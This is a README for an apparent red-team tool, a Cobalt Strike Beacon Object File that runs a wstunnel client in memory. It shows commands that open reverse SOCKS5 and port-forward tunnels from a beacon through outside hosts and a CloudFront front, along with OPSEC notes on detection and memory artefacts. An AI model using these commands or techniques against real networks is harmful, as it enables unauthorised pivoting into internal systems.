# wstunnel BOF

A Cobalt Strike Beacon Object File that is a [wstunnel](https://github.com/erebe/wstunnel) client.
It gives a beacon the tunnels of the upstream client — reverse and local SOCKS5, TCP
port forwards, UDP forwards and HTTP proxies — over the websocket transport of wstunnel
v10 and later (`ws://` and `wss://`), with nothing written to disk and no new process.

```
wstunnel wss://tunnel.example.com:443 -R socks5://0.0.0.0:1080 -R tcp://0.0.0.0:3390:10.0.0.5:3389
wstunnel-status
wstunnel-stop
```

## Read this first: what is verified, and what is not

**Not verified — do this in a lab before an engagement:**

1. **Interoperability with the real wstunnel server.** The real `wstunnel` could not be
   run on the machine this was built on (endpoint protection blocked the executable;
   that was not circumvented). Every protocol detail was taken from reading the
   upstream source at commit `5824834` (2026-12-09, crate version 11.1.0) and tested
   against `test/wst_ref_server.py`, a stand-in written from that source. The stand-in
   shares my reading of upstream, so a misreading would pass every test here and fail
   against the real server.
2. **Other Beacon versions and BOF loaders.** Execution was verified in one x64 Beacon
   running **Cobalt Strike 4.13**, using `cna/wstunnel.cna`. It still needs CS 4.9 or
   later because the engine handle uses `BeaconAddValue`; other versions and third-party
   loaders were not tested.
3. **Live visitor/data interoperability.** The final object was started against the live
   wstunnel service from a real Beacon, reported `running in the background`, and later
   stopped cleanly. A SOCKS visitor and end-to-end data transfer were not independently
   confirmed in that Beacon run.
4. **Only the CloudFront TLS handshake has been checked against the live service.**
   SChannel completed the handshake and certificate verification using the target's
   Windows trust store. This also regression-tests the fix for retaining input when
   SChannel returns `SEC_E_INCOMPLETE_MESSAGE`. A live visitor and end-to-end data
   transfer through the real wstunnel server have not been verified. Local tests still
   use Python's OpenSSL server and a root handed to the test loader (`--root-ca`);
   SChannel negotiated TLS 1.2 there, so that local test does not exercise TLS 1.3.
   Revocation is not checked (nor does the upstream client check it). Client
   certificates are not supported.

**Verified here (Windows build 26300, 2026-12-23):**

* The build is reproducible: `build.sh` and `build.cmd` produce a byte-identical
  `dist/wstunnel.x64.o`, and `tools/coff_layout.py` refuses to output an object that
  breaks the rules in "How it works".
* 38 integration tests pass (`test/run_tests.py`): every tunnel type in both
  directions, SOCKS5 UDP ASSOCIATE, a datagram to a UDP port nobody listens on,
  credentials, an upstream proxy, TLS — including `--tls-verify-certificate` accepting
  a certificate under a trusted root and refusing a misnamed, an expired and an
  untrusted one — pings, masking, 30 concurrent visitors and 4 MB through one of them,
  what status reports when something cannot work.
* The engine keeps working after Beacon's copy of the image is gone — tested by making
  it inaccessible, and by releasing it so the next load lands on the same address.
* `wstunnel-stop` releases everything the engine allocated. Over 360 start/stop
  cycles the memory after a stop was the same value in the great majority, with
  occasional one-time shifts of one to a few pages that did not continue.

## Usage

```
wstunnel ws[s]://SERVER[:port] {-L | -R} SPEC ... [options]
wstunnel-status [log]        state, each tunnel, the last error, the last 8 log lines
wstunnel-stop                stop the engine; every socket to the server is closed
wstunnel-selftest            built-in checks, no network
wstunnel-help                full syntax
```

`wstunnel` returns at once; the engine then runs in the beacon's process. One engine per
beacon: a second `wstunnel` command stops the running one and replaces it. `wstunnel`
with no arguments prints the syntax.

### Standalone EXE for diagnosis

`build.sh exe` and `build.cmd exe` also produce `dist/wstunnel.exe`. This is a normal
foreground console program built from the same parser, TLS, WebSocket and tunnel engine;
it does not use Beacon or the BOF persistence mechanism. Use it to separate server and
network problems from BOF loading problems:

```
wstunnel.exe wss://SERVER -P SECRET --tls-verify-certificate -R socks5://127.0.0.1:1080
```

It prints startup and engine errors directly. Press Ctrl+C (or Ctrl+Break) to stop it.
The BOF and EXE are built together so shared-code fixes apply to both.

### Tunnels

Reverse tunnels: the listener is on the SERVER, traffic leaves from the beacon's host.

```
-R socks5://[BIND:]PORT            dynamic SOCKS5 on the server     e.g. -R socks5://0.0.0.0:1080
-R tcp://[BIND:]PORT:HOST:PORT     static port forward              e.g. -R tcp://0.0.0.0:3390:10.0.0.5:3389
-R udp://[BIND:]PORT:HOST:PORT     UDP forward                      e.g. -R udp://0.0.0.0:5353:10.0.0.8:53
-R http://[BIND:]PORT              dynamic HTTP proxy on the server
```

Local tunnels: the listener is on THIS host, traffic leaves from the server.

```
-L socks5://[BIND:]PORT    -L tcp://[BIND:]PORT:HOST:PORT    -L udp://[BIND:]PORT:HOST:PORT    -L http://[BIND:]PORT
```

Options appended to a tunnel: `?timeout_sec=30` (udp, socks5 and http sessions; `0`
disables the idle timeout), `?login=U&password=P` (socks5, http), `?proxy_protocol`
(tcp).

### Coming from WSTunnel-CS (`WSClient.exe --rust-v11`)

WSTunnel-CS speaks the same v11 protocol, so its arguments translate one to one:

| WSClient.exe | this BOF |
| --- | --- |
| `--rust-v11` | nothing: this is the only protocol it speaks |
| `--server wss://HOST` | `wss://HOST` (port 443 unless written; `ws://` is 80) |
| `--path-prefix SECRET` | `-P SECRET` |
| `--tls-verify-certificate` | `--tls-verify-certificate` |
| `--reverse-socks 127.0.0.1:1080` | `-R socks5://127.0.0.1:1080` |
| `--tunnel 127.0.0.1:12345:127.0.0.1:22` | `-L tcp://127.0.0.1:12345:127.0.0.1:22` |

```
WSClient.exe --rust-v11 --server wss://DIST.cloudfront.net --path-prefix SECRET --tls-verify-certificate --reverse-socks 127.0.0.1:1080
```
```
wstunnel wss://DIST.cloudfront.net -P SECRET --tls-verify-certificate -R socks5://127.0.0.1:1080
```

A CloudFront front asks nothing extra of the request: the `Host` header is the bare
distribution domain, and when the CDN gives up waiting on a reverse tunnel's pending
request (HTTP 504) the request is simply sent again a second later. Only the 504 was
rehearsed against the stand-in server. Against the live distribution, the corrected
client completed the SChannel handshake and certificate verification, and a request
with an invalid diagnostic prefix produced the expected HTTP 400 rather than a TLS
error. The real prefix also ran without a TLS error, but its remote listener and
visitor/data path were not independently checked. Verification uses the target's own
Windows certificate store, the basis .NET gives WSClient.exe. A target that trusts the
distribution's signer should therefore pass with both clients and one that does not
fail with both; this client's status then says `root not trusted by this host`.

### Server options

| Option | Meaning |
| --- | --- |
| `-P`, `--http-upgrade-path-prefix SECRET` | path prefix of the upgrade request (default `v1`) |
| `--http-upgrade-credentials USER[:PASS]` | sent as `Authorization: Basic` |
| `-H`, `--http-headers "Name: value"` | repeatable; `Host:` is honoured |
| `--tls-verify-certificate` | validate the server certificate. **Off by default** |
| `--tls-sni-override NAME` | SNI, if not the server's name |
| `--websocket-mask-frame` | mask client frames. **Off by default**, as upstream |
| `--websocket-ping-frequency 30s` | whole seconds, or `Nm` / `Nh` |
| `--reverse-tunnel-connection-retry-max-backoff 1s` | backoff of a reverse tunnel's request |
| `-p`, `--http-proxy [USER:PASS@]HOST:PORT` | an upstream proxy, reached with CONNECT |
| `--debug` | log each tunnel and visitor to the operator console — lab only |
| `--quiet` | no "engine started" log line |

### What the operator sees

Captured from a real run (through the test loader, with a reference server):

```
wstunnel: running in the background: ws://127.0.0.1:45475 prefix=v1 auth=none verify=off mask=off ping=30s proxy=none | -R socks5://127.0.0.1:45477 | -R tcp://127.0.0.1:45479:127.0.0.1:45476 | -L socks5://127.0.0.1:45478
wstunnel: wstunnel-status shows the tunnels, wstunnel-stop ends it
```
```
wstunnel: running (started 2026-12-23 12:41:01 UTC, up 0s); sessions 2; sent 52 B; received 52 B
  -L socks5://127.0.0.1:45478 | listening | sessions=1 open=0
  -R socks5://127.0.0.1:45477 | listening | visitors=0 open=0
  -R tcp://127.0.0.1:45479:127.0.0.1:45476 | listening | visitors=1 open=0
  log: engine started: ...
```
```
wstunnel: stopped; 2 sessions, sent 52 B, received 52 B
```

A reverse tunnel's line reads `connecting` while its request is on the way,
`listening` once the server holds it, `visitor connected` while somebody is being
served, `reconnecting` in between, and `rejected by the server` with the reason when
the server answers 400. Reverse tunnels keep retrying on their own.

A tunnel that cannot work says why on its own line, since nobody sees the client's
side:

```
-L socks5://127.0.0.1:1080 | listening | sessions=1 open=0 failed=1 | rejected by server (HTTP 400): check the path prefix, credentials and server restrictions
-R tcp://0.0.0.0:3390:10.0.0.5:3389 | listening | visitors=1 open=0 | cannot connect to the destination
```

## How it works

Beacon frees a BOF's image when its entry point returns, so the engine cannot simply
keep running. Instead `go`:

1. stores the control block's address in Beacon's value store, which is how the later
   `status` and `stop` commands find the engine;
2. copies the whole image into one private `VirtualAlloc` block, fixes the absolute
   addresses inside the copy, and makes the code pages read-and-execute;
3. hands the copy to a Windows threadpool callback, which runs the engine loop; when it
   returns, a 39-byte stub releases the block.

Everything in the copy calls out through one function table inside the image
(`g_imp`), because the pointers Beacon resolved point to slots outside the copied
range. The build refuses any object that references an import from anywhere but
`wt_fill_imports`.

The engine is one `WSAPoll` loop: sessions pair a websocket with a local socket or a
SOCKS5/HTTP client, name lookups run on threadpool callbacks so the loop never waits,
and each direction pauses reading once 512 KB is queued. Reverse tunnels keep one
upgrade request pending at the server; one that nobody answers within 30 s is sent
again without a word, as the upstream client does.

Limits: 16 tunnels in total (reverse and local together), 512 sessions at once, 512 KB
queued per session and direction, datagrams up to 65,280 bytes.

## OPSEC notes

**On the network** (the same as the upstream client by default, which is not the same
as inconspicuous):

* One HTTP/1.1 upgrade per session: `GET /<prefix>/events`, lower-case header names,
  `Sec-WebSocket-Protocol: v1, authorization.bearer.<JWT>`. The JWT's signature uses a
  random key — the server does not check it — and its claims are only base64: anyone
  inspecting the traffic can read the tunnel type and, for a TCP or UDP forward, the
  destination and port.
* Client frames are **unmasked by default**, as upstream defaults. RFC 6455 requires
  clients to mask, so this is a deliberate protocol violation and an obvious signature.
  `--websocket-mask-frame` makes the client compliant.
* The server certificate is **not verified by default**, as upstream defaults. Pass
  `--tls-verify-certificate` on an engagement.
* Nothing encrypts the tunnelled data beyond TLS. With `ws://` everything is in the
  clear, including any SOCKS5 or proxy credentials, which travel in the token.
* A ping every 30 s. A reverse tunnel's pending request is held for up to 30 s and
  then sent again. TCP keepalive probes after 60 s, then every 10 s.

**On the host:**

* No file, registry or process artefact. The object creates no thread itself: the
  engine runs on a Windows threadpool worker, which the system may start for it.
* About 320 KB of private committed memory while running idle, of which 82 KB is
  **unbacked executable memory** (the copy of this object) — memory scanners flag
  exactly that. The first start also leaves about 250 KB behind for the life of the
  process (not itemised: threadpool, winsock, heap). `wstunnel-stop` releases the
  engine's part.
* Beacon API used: `BeaconOutput`, `BeaconDataParse`/`Int`/`Extract`,
  `BeaconAddValue`/`GetValue`/`RemoveValue`, and `BeaconPrintf` — only with `--debug`.
* Win32 imports (65): `KERNEL32` (heap, SRW locks, events, `VirtualAlloc`, `VirtualFree`,
  `VirtualProtect`, `TrySubmitThreadpoolCallback`, time), `WS2_32` (sockets, `WSAPoll`,
  `WSAStartup`, `GetAddrInfoW`), `SECUR32`/`SCHANNEL` (TLS), `CRYPT32` (certificate
  validation), `BCRYPT` (`BCryptGenRandom`).
* Listeners bind to the address you give; use `127.0.0.1` rather than `0.0.0.0` unless
  other hosts on the segment should reach them.

## Differences from the upstream client

* Only the websocket transport. QUIC / WebTransport (`wts://`) is not supported.
* No client certificates.
* These upstream options are accepted, so that a command line written for upstream
  parses, but have no effect: `--connection-min-idle`, `--connection-retry-max-backoff`,
  `--dns-resolver`, `--dns-resolver-prefer-ipv4`, `--socket-so-mark`, `--tls-sni-disable`,
  `--tls-certificate`, `--tls-private-key`, `--tls-ech-enable`. In particular no
  connections are kept idle in reserve, so each new session pays for its own
  connect, TLS and upgrade.
* Not parsed: `--restrict-to` and restriction files, `--http-headers-file` (use `-H`),
  SOCKS5 over stdio, transparent proxying.
* One engine and one command line per beacon.

## Building and testing

Needs an x86_64 MinGW-w64 toolchain (TDM-GCC 10 or later works) and Python 3.

```
./build.sh              # or: build.cmd
./build.sh test         # also builds the loader and runs the whole suite
python test/run_tests.py socks5 wss     # the tests whose name contains a fragment
```

`tools/coff_layout.py` writes three numbers into the object after linking and audits
it. It fails the build when an undefined symbol is anything but a
`LIBRARY$Function` or Beacon API import that exists on this machine, when the code
section holds an absolute address, or when a writable section starts inside the range
the copy protects as executable. BOF sources are compiled with `-mcmodel=small`: MinGW's
default medium model emits COMDAT `.rdata$.refptr.*` sections that CS 4.13's BOF loader
did not execute. The audit rejects those sections to prevent regression. Tests also
model `bof_pack`'s real length-prefixed `z` strings and `BeaconDataExtract` return pointer.

The tests do not use the real wstunnel. `test/wst_ref_server.py` is a stand-in for the
server, written from the upstream source: the same refusals, the same 101, the same
cookie for reverse SOCKS5 and HTTP tunnels, the same idle rules. `tools/bofload.c`
loads the object the way Beacon does and then destroys the image, so anything still
running out of the old copy crashes instead of passing by luck.

`--tls-verify-certificate` poses a problem the other options do not: windows trusts
only the roots in the system's stores, and the tests do not add to those. The loader's
`--root-ca FILE` is the way around it. The object builds the server's chain with one
call into crypt32; the loader resolves that one import to the same call on a chain
engine of its own process, whose single trust anchor is the DER certificate in FILE.
What windows then decides — name, validity, usage — is its real decision on the
object's own arguments. The reference server presents a certificate signed through an
intermediate CA, the shape of a public one, and one of the tests hands the loader a
root that signed nothing, to show the engine is no rubber stamp.

To test against a real server, which this build has not had:

```
wstunnel server ws://0.0.0.0:8081 --restrict-http-upgrade-path-prefix secret
```
```
wstunnel ws://SERVER:8081 -P secret -R socks5://0.0.0.0:1080
```

Go through every tunnel type in both directions by hand, with `wstunnel-status log`.
The integration suite cannot be pointed at a real server: it reads the reference
server's event log to check what the wire carried.

## Layout

```
src/wt_bof.c       entry points, argument handling, status and stop, selftest
src/wt_persist.c   the private copy and the threadpool hand-off
src/wt_engine.c    tunnels, sessions, the poll loop, SOCKS5 and HTTP handshakes
src/wt_tls.c       SChannel
src/wt_ws.c        websocket framing
src/wt_jwt.c       the tunnel token
src/wt_socks5.c    SOCKS5 and HTTP-proxy request parsing
src/wt_args.c      command line
src/wt_crypto.c    SHA-1, SHA-256, HMAC
src/wt_libc.c      the libc routines, with no CRT
src/wt_imports.c   the one file that names imports
include/beacon.h   Beacon API
tools/             build audit, test loader, selftest vectors
test/              reference server, integration suite, native unit tests
cna/               the folder to hand to an operator: wstunnel.cna and, next to it,
                   wstunnel.x64.o (the build copies it there)
```

Upstream: <https://github.com/erebe/wstunnel>, BSD 3-Clause. This object was written
from a reading of the upstream source and contains none of its code.
